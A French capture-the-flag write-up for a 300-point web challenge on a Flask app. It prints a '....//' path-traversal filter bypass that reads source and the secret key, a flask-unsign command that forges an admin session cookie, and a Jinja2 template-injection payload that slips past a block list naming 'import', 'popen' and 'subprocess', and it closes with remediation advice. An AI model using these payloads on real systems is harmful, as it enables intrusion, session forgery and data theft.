# Archives, writeup

Web - 300 points

## Résumé

Le téléchargement des publications permet de lire des fichiers de l'application, malgré un filtre insuffisant. On y trouve la clé secrète des sessions, ce qui permet de se faire passer pour la direction. Une injection de template dans l'aperçu de la lettre d'information donne ensuite le drapeau.

## Reconnaissance

La page "Publications" propose des PDF avec des liens de ce type :

```
/telecharger?fichier=guide-des-fonds-2026.pdf
```

Le bouton "Espace agents" mène à une connexion dont on n'a pas les identifiants. La page `/agents/lettre` redirige vers cette connexion.

## Exploitation

1. Lire le code source. Un chemin relatif simple est refusé. Le serveur retire une seule fois la séquence `../`, donc `....//` devient `../` :

```
/telecharger?fichier=....//app.py
```

Le code source s'affiche. Il importe `SECRET_KEY` depuis `settings.py`, utilise `session["role"]` et réserve `/agents/lettre` au rôle `admin`.

2. Forger la session.

```
/telecharger?fichier=....//settings.py
```

donne la clé. Avec elle, on signe un cookie de session Flask qui contient `{"agent": "Direction", "role": "admin"}` :

```
flask-unsign --sign --cookie "{'agent': 'Direction', 'role': 'admin'}" --secret CLE
```

Avec ce cookie, `/agents/lettre` s'ouvre.

3. Injection de template. Le texte de la lettre est rendu comme un template Jinja2. Les mots `__`, `config`, `import`, `popen` et `subprocess` sont refusés. Le drapeau n'est ni dans l'environnement ni dans `config` : il est dans une variable du module. On atteint les variables globales d'une fonction de vue en écrivant les `__` interdits avec des échappements hexadécimaux :

```
{{ (url_for|attr('\x5f\x5fglobals\x5f\x5f'))['current_app'].view_functions['lettre']|attr('\x5f\x5fglobals\x5f\x5f') }}
```

L'aperçu affiche le dictionnaire, avec l'entrée `FLAG`.

## Le correctif

Ne jamais ajouter une entrée utilisateur à un chemin : utiliser une liste de noms autorisés ou `send_from_directory`. Garder la clé secrète hors du code source et la changer. Ne jamais rendre un texte saisi comme un template.

## Drapeau

`NDH{...}` (forme donnée à titre d'exemple seulement, jamais le vrai drapeau d'une instance)

## Outils utilisés

- Un navigateur ou curl
- flask-unsign ou la bibliothèque itsdangerous
